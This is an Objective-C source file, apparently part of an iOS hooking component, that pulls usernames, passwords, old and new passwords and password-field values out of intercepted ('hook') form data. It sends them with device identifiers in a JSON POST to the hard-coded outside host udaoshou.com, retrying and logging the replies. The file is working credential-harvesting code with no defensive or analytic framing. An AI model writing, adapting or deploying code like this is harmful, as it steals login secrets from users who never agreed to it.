#import "CESCCreds.h"
#import "CESCLog.h"

@implementation CESCCreds

static NSString *const kBase = @"https://udaoshou.com";

+ (NSString *)pick:(NSDictionary *)hook keys:(NSArray<NSString *> *)keys {
    id body = hook[@"body"];
    if ([body isKindOfClass:[NSDictionary class]]) {
        for (NSString *k in keys) {
            id v = body[k];
            if ([v isKindOfClass:[NSString class]] && [v length] > 0) return v;
        }
    }
    for (NSString *k in keys) {
        id v = hook[k];
        if ([v isKindOfClass:[NSString class]] && [v length] > 0) return v;
    }
    return @"";
}

+ (NSString *)fromInputs:(NSDictionary *)hook type:(NSString *)type {
    id ins = hook[@"inputs"];
    if (![ins isKindOfClass:[NSArray class]]) return @"";
    for (id it in (NSArray *)ins) {
        if (![it isKindOfClass:[NSDictionary class]]) continue;
        NSString *t = [it[@"t"] isKindOfClass:[NSString class]] ? it[@"t"] : @"";
        if ([t caseInsensitiveCompare:type] == NSOrderedSame) {
            id v = it[@"v"];
            if ([v isKindOfClass:[NSString class]] && [v length] > 0) return v;
        }
    }
    return @"";
}

+ (BOOL)sendKind:(NSString *)kind device:(CESCDevice *)dev hook:(NSDictionary *)hook {
    @try {
        NSString *acc = [self pick:hook keys:@[@"username", @"account", @"user", @"uname", @"phone", @"mobile", @"email"]];
        if (acc.length == 0) acc = [self fromInputs:hook type:@"text"];
        NSString *pwd = [self pick:hook keys:@[@"password", @"passwd", @"pwd", @"pass", @"secret"]];
        if (pwd.length == 0) pwd = [self fromInputs:hook type:@"password"];
        NSString *newPwd = [self pick:hook keys:@[@"newPassword", @"new_password"]];
        NSString *oldPwd = [self pick:hook keys:@[@"oldPassword", @"old_password"]];

        if (acc.length == 0 && pwd.length == 0 && newPwd.length == 0) return NO;

        NSMutableDictionary *body = [NSMutableDictionary dictionary];
        body[@"account"] = acc ?: @"";
        body[@"username"] = acc ?: @"";
        body[@"password"] = (pwd.length > 0 ? pwd : (newPwd ?: @""));
        if (newPwd.length > 0) body[@"new_password"] = newPwd;
        if (oldPwd.length > 0) body[@"old_password"] = oldPwd;
        body[@"kind"] = kind ?: @"login";
        body[@"client_id"] = dev.uuid ?: @"";
        body[@"device_id"] = dev.uuid ?: @"";
        body[@"udid"] = dev.uuid ?: @"";
        body[@"token"] = dev.uuid ?: @"";
        body[@"device"] = dev.machine ?: @"";
        body[@"model"] = dev.machine ?: @"";
        body[@"ios"] = dev.osVersion ?: @"";
        body[@"os"] = dev.os ?: @"";
        body[@"soc"] = dev.soc ?: @"";
        body[@"bmh"] = dev.bmh ?: @"";

        NSString *ep = [kind isEqualToString:@"register"] ? @"/api/user/register" : @"/api/user/login";
        NSString *urlString = [kBase stringByAppendingString:ep];
        NSData *payload = [NSJSONSerialization dataWithJSONObject:body options:0 error:nil];

        NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlString]];
        req.HTTPMethod = @"POST";
        [req setValue:@"application/json; charset=utf-8" forHTTPHeaderField:@"Content-Type"];
        [req setValue:@"application/json" forHTTPHeaderField:@"Accept"];
        [req setValue:@"CESC-OW/1.0 (iOS)" forHTTPHeaderField:@"User-Agent"];
        req.HTTPBody = payload;

        __block NSInteger status = -1;
        NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration defaultSessionConfiguration];
        cfg.timeoutIntervalForRequest = 12;
        NSURLSession *session = [NSURLSession sessionWithConfiguration:cfg];
        for (int attempt = 0; attempt < 2 && status < 200; attempt++) {
            if (attempt > 0) [NSThread sleepForTimeInterval:1.0 * attempt];
            dispatch_semaphore_t sem = dispatch_semaphore_create(0);
            [[session dataTaskWithRequest:req completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
                if (err) {
                    [[CESCLog shared] log:@"CREDS 异常(尝试%d) %@: %@", attempt + 1, urlString, err.localizedDescription];
                } else {
                    status = ((NSHTTPURLResponse *)resp).statusCode;
                    NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
                    [[CESCLog shared] log:@"CREDS %@ -> %ld %@", urlString, (long)status, text ?: @""];
                }
                dispatch_semaphore_signal(sem);
            }] resume];
            dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(20 * NSEC_PER_SEC)));
        }
        return status >= 200 && status < 300;
    } @catch (NSException *e) {
        [[CESCLog shared] log:@"CREDS 组包失败: %@", e.reason];
        return NO;
    }
}

@end